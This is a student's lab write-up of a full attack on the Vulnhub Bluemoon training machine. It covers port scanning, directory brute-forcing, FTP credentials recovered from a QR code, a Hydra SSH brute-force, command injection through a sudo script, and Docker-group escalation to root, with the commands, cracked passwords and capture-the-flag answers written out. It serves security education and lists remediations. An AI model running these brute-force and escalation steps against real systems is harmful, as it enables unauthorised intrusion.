# IKB21403 Vulnerability Analysis – Lab 2: Vulnhub Bluemoon

**Name:** Nurul Rabiatul Ifah Binti Mohd Azizi (L01-B01)
**Student ID:** 52215125410
**Course:** BCS
**Target machine:** [Bluemoon (Vulnhub)](https://www.vulnhub.com/entry/bluemoon-2021,679/)

---

## Overview

This lab walks through a full attack chain on the Bluemoon Vulnhub machine: from network reconnaissance, to web enumeration, credential extraction from a QR code, FTP file retrieval, SSH brute-force, sudo script abuse, and finally Docker-based privilege escalation to root.

**Setup:** Download the Bluemoon OVA from Vulnhub, import it into VirtualBox, and power it on alongside a Kali Linux attacker machine on the same network.

---

## Phase 1: Reconnaissance & Port Scanning

### Check attacker IP address

```bash
ifconfig
```

`ifconfig` shows the IP address of our own Kali machine (interface `eth0`, `172.20.10.7`) so we know which network range to scan.

![ifconfig output](screenshots/p1-01-ifconfig.png)

### Discover the target on the network

```bash
nmap -sn 172.20.10.0/24
```

A ping scan across the whole subnet to find live hosts. `172.20.10.6` responds with a VirtualBox virtual NIC MAC address, so this is the Bluemoon target.

![nmap ping scan](screenshots/p1-02-nmap-sn-scan.png)

**Findings:** A ping sweep of `172.20.10.0/24` found 5 hosts up, including `172.20.10.6`, identified as the Bluemoon target by its VirtualBox NIC vendor MAC address.

**Evidence (Interpretation/Analysis):** `nmap -sn` quickly maps out which hosts are alive on the network without touching individual ports. This narrows down the attack surface to one specific IP before deeper scanning.

---

## Phase 2: Web Enumeration & Credential Extraction

### Browse the target's web service

Visiting `http://172.20.10.6` in the browser shows a "Welcome" page with no useful text or links.

![Welcome web page](screenshots/p2-01-welcome-page.png)

### Directory brute-forcing

Since the page has nothing useful, directory brute-forcing is used with the wordlist `directory-list-2.3-medium.txt` (located at `/usr/share/wordlist/dirbuster`) to find hidden paths, for example with Gobuster or Dirbuster.

This reveals a hidden directory: `/hidden_text`.

![Hidden text maintenance page](screenshots/p2-02-hidden-text-maintenance.png)

Inside `/hidden_text` there is a "Thank you…" link, which leads to a QR code image (`.QR_C0d3.png`).

![QR code image](screenshots/p2-03-qr-code.png)

### Decode the QR code

The QR code image is uploaded to [zxing.org/w/decode](https://zxing.org/w/decode.jspx) for decoding. The decoded content is a bash script containing FTP login credentials:

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword
ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

**Credentials found:**
- **User:** `userftp`
- **Password:** `ftpp@ssword`

![zxing decode result](screenshots/p2-04-zxing-decode.png)

**Findings:** Directory brute-forcing uncovered a hidden `/hidden_text` path with a disguised "Thank you" link to a QR code image. Decoding the QR code revealed hardcoded FTP credentials embedded inside a shell script.

**Evidence (Interpretation/Analysis):** Hiding credentials inside a QR code on a public web server does not make them secure — anyone who finds the hidden path can decode the image in seconds with a free online tool. This is a form of "security through obscurity," which is not real protection.

---

## Phase 3: FTP Exploitation & File Retrieval

### Connect to FTP with the extracted credentials

```bash
ftp 172.20.10.6
ls
get information.txt
get p_lists.txt
```

Login succeeds with `userftp` / `ftpp@ssword`. Two files are listed and downloaded: `information.txt` and `p_lists.txt`.

![FTP login and file download](screenshots/p3-01-ftp-login-download.png)

### Inspect the downloaded files

```bash
cat information.txt
```

The file contains a note addressed to a user, hinting at a weak password:

> Hello robin …! I'm Already Told You About Your Password Weakness. I will give a Password list. You May Choose Anyone of The Password.

![information.txt content](screenshots/p3-02-information-txt.png)

```bash
cat p_lists.txt
```

This file is a custom password dictionary — a list of candidate passwords to try.

![p_lists.txt content](screenshots/p3-03-p-lists-cat.png)

**Findings:**
- `information.txt` identifies the target user as **robin** and hints that his password is weak.
- `p_lists.txt` is a custom password wordlist, clearly meant to be used for a brute-force attack.

**Evidence (Interpretation/Analysis):** The FTP service allowed anonymous-style access with weak hardcoded credentials, directly handing over two files that point straight at the next attack step (cracking robin's SSH password). This shows how a single leaked credential can cascade into further compromise.

---

## Phase 4: SSH Brute-Force & Initial Access (robin)

### Crack robin's SSH password with Hydra

```bash
hydra -l robin -P p_lists.txt ssh://172.20.10.6
```

Hydra finds a valid password on the first attempt:

- **Login:** `robin`
- **Password:** `k4rv3ndh4nh4ck3r`

![Hydra successful crack](screenshots/p4-01-hydra-crack.png)

### Log in via SSH

```bash
ssh robin@172.20.10.6
```

Login succeeds, confirming shell access as user `robin` on `Linux BlueMoon 4.19.0-14-amd64`.

![SSH login as robin](screenshots/p4-02-ssh-login.png)

### Retrieve Flag 1

```bash
ls -al
cat user1.txt
```

**Flag 1:** `Fl4g{u5er1r34ch3d5ucc355fully}`

![User-1 flag](screenshots/p4-03-user1-flag.png)

### Enumerate sudo privileges

```bash
sudo -l
```

Robin is allowed to run `/home/robin/project/feedback.sh` as user **jerry**, without a password.

![sudo -l output](screenshots/p4-04-sudo-l.png)

### Inspect the sudo-permitted script

```bash
cd project
ls
cat feedback.sh
```

The script asks for a name and "feedback," then **executes the feedback input as a shell command** (`$feedback 2>/dev/null`) — a classic command injection flaw.

![feedback.sh source](screenshots/p4-05-feedback-sh.png)

**Findings:** Hydra cracked robin's SSH password (`k4rv3ndh4nh4ck3r`) from the custom wordlist on the first try. The first flag was found in robin's home directory. `sudo -l` showed robin can run `feedback.sh` as user jerry without a password, and the script's source code reveals it executes unsanitized user input as a command.

**Evidence (Interpretation/Analysis):** A weak, dictionary-based password let an automated tool crack SSH access almost instantly. The sudo rule combined with unsafe input handling in `feedback.sh` turns a harmless-looking "feedback form" into a privilege escalation path to another user account.

---

## Phase 5: Lateral Privilege Escalation (robin → jerry)

### Exploit the feedback script

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

- **Name:** `jerry`
- **Feedback:** `/bin/bash`

Because the script runs the feedback input as a command, entering `/bin/bash` spawns an interactive shell as **jerry**.

```bash
whoami
pwd
cd /home/jerry
ls
cat user2.txt
```

**Flag 2:** `Fl4g{Y0ur34ch3du53r25uc355fuly}`

The flag also hints at the next step: *"You Are Reached Near To Me … Try To Find – Root."*

![feedback.sh exploited as jerry](screenshots/p5-01-feedback-exploit-jerry.png)

### Upgrade to an interactive shell and check group membership

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
id
```

User **jerry** belongs to the **docker** group.

### Docker privilege escalation to root

```bash
docker image ls
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
id
cd /home
ls
cd /root
ls -al
cat root.txt
```

Mounting the host's root filesystem (`/`) into a container and `chroot`-ing into it gives a shell running as **root** on the host.

**Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

![Docker escalation and root flag](screenshots/p5-02-docker-root-flag.png)

**Findings:** The `feedback.sh` script's command injection flaw was exploited to pivot from robin to jerry, revealing the second flag. Jerry's membership in the `docker` group allowed mounting the entire host filesystem into an Alpine container, giving full root access and the final flag.

**Evidence (Interpretation/Analysis):** Membership in the `docker` group is effectively equivalent to root access on the host, because any container can mount and modify the host filesystem. This is a well-known and critical misconfiguration — Docker group membership should never be handed to standard users without strict controls.

---

## Key Themes Across the Attack Chain

1. **Web Directory Enumeration & Hidden Media:** Brute-forcing directories reveals a hidden `/hidden_text` path containing a link to a QR code image, which decodes into hardcoded FTP credentials.
2. **FTP Data Harvesting & Password Brute-Forcing:** The FTP service hands over a file identifying the target user (robin) and a custom password dictionary, enabling SSH cracking via Hydra.
3. **Lateral Movement & Script Injection:** A sudo-permitted script (`feedback.sh`) accepts unvalidated input, allowing `/bin/bash` to be injected and executed as user jerry.
4. **Docker Root Privilege Escalation:** Jerry's membership in the `docker` group allows mounting the host root filesystem into an Alpine container, achieving full root access.

---

## Key Vulnerabilities & Remediation

| Vulnerability | Issue | Fix |
|---|---|---|
| Hardcoded credentials in web assets | Plaintext FTP login details stored inside a QR code hosted on a public web server. | Remove static credentials from web assets; use secure secret management. |
| Weak password policy | User robin used a dictionary password vulnerable to brute-forcing. | Enforce strong passphrase policies, rate-limit SSH login attempts, and use key-based SSH authentication. |
| Insecure sudo script input handling | `feedback.sh` executed unvalidated command strings from user input. | Sanitize all user inputs, restrict interactive commands, and avoid using sudo wrapper scripts for arbitrary input. |
| Unrestricted Docker group membership | Adding non-root users (jerry) to the `docker` group grants root-equivalent access on the host. | Restrict Docker socket/group access; use rootless Docker configurations where possible. |

---

## Flags Summary

| Flag | Value |
|------|-------|
| User-1 (robin) | `Fl4g{u5er1r34ch3d5ucc355fully}` |
| User-2 (jerry) | `Fl4g{Y0ur34ch3du53r25uc355fuly}` |
| Root | `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}` |

> **Note:** This exercise was performed only on the Bluemoon Vulnhub machine in an isolated lab environment for educational purposes. Do not scan, brute-force, or exploit systems without explicit permission.
